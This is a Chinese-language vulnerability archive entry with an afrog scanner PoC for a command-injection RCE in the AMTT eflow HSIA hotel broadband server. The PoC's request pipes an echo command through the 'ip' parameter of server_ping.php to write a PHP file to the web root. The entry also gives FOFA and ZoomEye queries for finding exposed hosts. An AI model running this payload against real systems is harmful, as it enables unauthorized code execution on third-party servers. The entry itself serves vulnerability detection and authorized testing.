---
title: 'amtt-eflow-hsia-server-ping-rce: Amtt eflow Hsia Server Ping RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: amtt eflow hsia server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/amtt-eflow-hsia-server-ping-rce.yaml
biupoc_url: https://poc.biu.life/ti/tlodmrS899z07Z9RQD2ULxbxY1-EH2zV244sTSsNa3PIhM0J8josIEiEEBgCLRYp0SUW-jEwN2nhz6vUzVSVuWeOVpAUCTIIIyGFX2BgJw
references:
- https://www.vulncheck.com/advisories/amtt-hibos-command-injection-rce-via-server-ping-php
- https://cve.imfht.com/detail/CVE-2016-15048?lang=en
---

# amtt-eflow-hsia-server-ping-rce: Amtt eflow Hsia Server Ping RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tlodmrS899z07Z9RQD2ULxbxY1-EH2zV244sTSsNa3PIhM0J8josIEiEEBgCLRYp0SUW-jEwN2nhz6vUzVSVuWeOVpAUCTIIIyGFX2BgJw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：amtt eflow hsia server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="酒店宽带运营系统"zoomeye: app="安美数字酒店宽带运营系统"

## PoC

```yaml
id: amtt-eflow-hsia-server-ping-rce

info:
  name: Amtt eflow Hsia Server Ping RCE
  author: YekkoY
  severity: high
  verified: false
  description: |-
    fofa: title="酒店宽带运营系统"
    zoomeye: app="安美数字酒店宽带运营系统"
  reference:
    - https://amttgroup.com/product-01-HSIA.html
  tags: amtt,eflow,hsia,rce
  created: 2023/10/25

set:
  r2: randomLowercase(10)
rules:
  r0:
    request:
      method: GET
      path: /manager/radius/server_ping.php?ip=127.0.0.1|echo%20"<?php%20echo%20md5({{r2}});unlink(__FILE__);?>">../../{{r2}}.php&id=1
    expression: response.status == 200 && response.body.bcontains(b"parent.doTestResult")
  r1:
    request:
      method: GET
      path: /{{r2}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(r2)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_amtt-eflow-hsia-server-ping-rce-amtt-eflow-hsia-server-ping-rce.yaml`](../../pocs/2025/2025_amtt-eflow-hsia-server-ping-rce-amtt-eflow-hsia-server-ping-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/amtt-eflow-hsia-server-ping-rce.yaml
- https://www.vulncheck.com/advisories/amtt-hibos-command-injection-rce-via-server-ping-php
- https://cve.imfht.com/detail/CVE-2016-15048?lang=en
